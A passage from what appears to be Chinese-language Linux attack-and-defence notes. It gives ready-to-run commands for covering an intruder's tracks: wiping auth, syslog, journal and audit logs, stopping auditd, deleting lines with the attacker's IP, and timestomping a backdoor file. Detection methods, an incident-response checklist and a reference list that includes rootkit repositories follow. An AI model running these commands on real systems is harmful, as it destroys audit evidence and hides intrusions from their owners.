utmpdump /var/log/wtmp > /tmp/wtmp.txt
# 编辑删除特定记录后导入
utmpdump -r < /tmp/wtmp.txt > /var/log/wtmp

# 使用工具清除特定用户的登录记录
# logtamper 等工具可以精确删除指定 IP/用户的记录

# 清除 lastlog
> /var/log/lastlog
```

####    系统日志清理

```bash
# 清除 auth 日志（SSH 登录记录）
echo "" > /var/log/auth.log

# 清除 syslog
echo "" > /var/log/syslog

# 清除特定关键词的日志行
sed -i '/攻击机IP/d' /var/log/auth.log

# 清除 journal 日志
journalctl --vacuum-time=1s

# 清除 audit 日志
echo "" > /var/log/audit/audit.log
```

####    文件时间戳伪造（timestomp）

```bash
# 修改文件的修改时间和访问时间
touch -t 202301010000 /tmp/backdoor.sh

# 参考另一个文件的时间戳
touch -r /bin/ls /tmp/backdoor.sh

# 同时修改 atime 和 mtime
touch -a -m -t 202301010000.00 /tmp/backdoor.sh
```

####    Auditd 日志规避

```bash
# 停止 auditd 服务
service auditd stop

# 清除 audit 规则
auditctl -D

# 从 audit 日志中删除特定记录
sed -i '/特定关键词/d' /var/log/audit/audit.log
```

####    痕迹清理检测

- **日志完整性校验**：对关键日志文件进行 hash 校验，定期比对
- **日志断裂检测**：监控日志文件大小突然减小或时间戳出现跳变
- **文件时间戳异常**：mtime 早于 ctime 的文件（正常情况下不可能，除非被 `touch` 修改过）
- **auditd 状态监控**：监控 auditd 服务是否被停止或规则被清除
- **远程日志备份**：将日志实时同步到远程日志服务器，攻击者无法在本地清除

##  0x0E    HIDS/EDR 检测方法论

TODO

##  0x0F    安全软件收集

参考[开源安全项目清单](https://raw.githubusercontent.com/Bypass007/Safety-Project-Collection/master/README.md)

####    实战应急响应 Checklist

当怀疑主机被入侵时，按以下顺序快速排查：

```bash
# 1. 检查异常进程
ps auxf
top -bn1

# 2. 检查网络连接
ss -antp
netstat -antp

# 3. 检查异常用户和 SSH
cat /etc/passwd | awk -F: '$3==0{print}'
cat /root/.ssh/authorized_keys
last -i

# 4. 检查定时任务
crontab -l
ls -la /etc/cron.d/
cat /etc/crontab

# 5. 检查 SUID 文件
find / -perm -4000 -type f 2>/dev/null

# 6. 检查内核模块
lsmod
cat /proc/modules

# 7. 检查 LD_PRELOAD
cat /etc/ld.so.preload
env | grep LD_PRELOAD

# 8. 检查系统服务
systemctl list-unit-files --type=service | grep enabled

# 9. 检查可疑文件
find /tmp /var/tmp /dev/shm -type f -executable 2>/dev/null
find / -name ".*" -type f 2>/dev/null | head -20

# 10. 检查日志
tail -100 /var/log/auth.log
journalctl -xe --no-pager | tail -50
```

##  0x10    参考
-   [反弹Shell，看这一篇就够了](https://xz.aliyun.com/t/9488?u_atoken=ba042e2abcd2eb75127d6e0d58f1fcba&u_asig=0a472f9017303729323367295e0040)
-   [HIDS 常见检测原理](https://segmentfault.com/a/1190000043496037?u_atoken=9d1b6e7ba6f45bfc74e3197aafdfacae&u_asig=1a0c65c917304505664322721e003d)
-   [如何优雅的隐藏你的 Webshell](https://zu1k.com/posts/security/web-security/hide-your-webshell/#%E7%9B%B4%E6%8E%A5%E6%89%A7%E8%A1%8C)
-   [全链路内存马系列之 ebpf 内核马](https://github.com/veo/ebpf_shell)
-   [一文详解Webshell](https://www.freebuf.com/articles/web/235651.html)
-   [Linux中基于eBPF的恶意利用与检测机制](https://www.cnxct.com/evil-use-ebpf-and-how-to-detect-ebpf-rootkit-in-linux/)
-   [通过chkrootkit学习如何在linux下检测RootKit](https://www.giantbranch.cn/2018/10/09/通过chkrootkit学习如何在linux下检测RootKit/)
-   [LKM Linux rootkit - Reptile](https://github.com/f0rb1dd3n/Reptile)
-   [检测Linux rootkit入侵威胁](https://help.aliyun.com/zh/security-center/user-guide/detect-linux-rootkit-intrusions)
-   [云安全中心反弹Shell多维检测技术详解](https://help.aliyun.com/zh/security-center/user-guide/detect-reverse-shells-from-multiple-dimensions?spm=a2c4g.11186623.help-menu-28498.d_2_5_0_3_1.57ae7370LjotGR&scm=20140722.H_206139._.OR_help-T_cn#DAS#zh-V_1)
-   [警惕利用Linux预加载型恶意动态链接库的后门](https://www.freebuf.com/column/162604.html)
-   [最新Linux挖矿程序kworkerds分析](https://www.freebuf.com/articles/system/201402.html)
-   [优秀开源项目清单](https://www.icorgi.cn/project.html)
-   [linux环境下无文件执行elf](https://blog.spoock.com/2019/08/27/elf-in-memory-execution/)
-   [Linux权限维持之进程注入](https://payloads.online/archivers/2020-01-01/2/)
-   [ptrace实现代码注入](https://m0nkee.github.io/2015/08/20/play-ptrace/)
-   [Linux ELF无文件内存执行学习小记](https://xeldax.top/article/linux_no_file_elf_mem_execute)
-   [How BPF-Enabled Malware Works](https://www.trendmicro.com/vinfo/us/security/news/threat-landscape/how-bpf-enabled-malware-works-bracing-for-emerging-threats)
-   [零系统调用的暗度陈仓：深度解构io_uring新型rootkit的攻击防护](https://mp.weixin.qq.com/s?__biz=MzU3ODAyMjg4OQ==&mid=2247496377&idx=1&sn=27cbb8a50866b909bd9a1cb441df1a6f&subscene=0)
-   [Polkit pkexec 权限提升漏洞（CVE-2021-4034）](https://github.com/vulhub/vulhub/blob/master/polkit/CVE-2021-4034/README.zh-cn.md)
-   [【云原生攻防研究】容器逃逸技术概览](https://mp.weixin.qq.com/s?__biz=MzIyODYzNTU2OA==&mid=2247487393&idx=1&sn=6cec3da009d25cb1c766bb9dae809a86&scene=21#wechat_redirect)
-   [Tools and Techniques for Red Team / Penetration Testing](https://github.com/A-poc/RedTeam-Tools)
-   [网络安全应急排查手册](https://books.noptrace.com/linux/0.%E5%B0%81%E9%9D%A2/)
-   [如何利用Elkeid发现生产网内恶意行为](https://www.anquanke.com/post/id/250881)
-   [bad-bpf: eBPF 恶意利用工具集](https://github.com/pathtofile/bad-bpf)
-   [Diamorphine LKM Rootkit](https://github.com/m0nad/Diamorphine)
-   [KoviD LKM Rootkit](https://github.com/carloslack/KoviD)
-   [GTFOBins: SUID 提权参考](https://gtfobins.github.io/)
-   [iodine: DNS 隧道工具](https://code.kryo.se/iodine/)
-   [dnscat2: 加密 DNS 隧道](https://github.com/iagox86/dnscat2)
-   [redis-rogue-server: Redis 主从复制 RCE](https://github.com/n0b0dyCN/redis-rogue-server)
-   [MITRE ATT&CK for Linux](https://attack.mitre.org/matrices/enterprise/linux/)
-   [curing: io_uring rootkit](https://github.com/armosec/curing)
-   [Tetragon: eBPF runtime enforcement](https://github.com/cilium/tetragon)
-   [Falco: Cloud-Native Runtime Security](https://github.com/falcosecurity/falco)
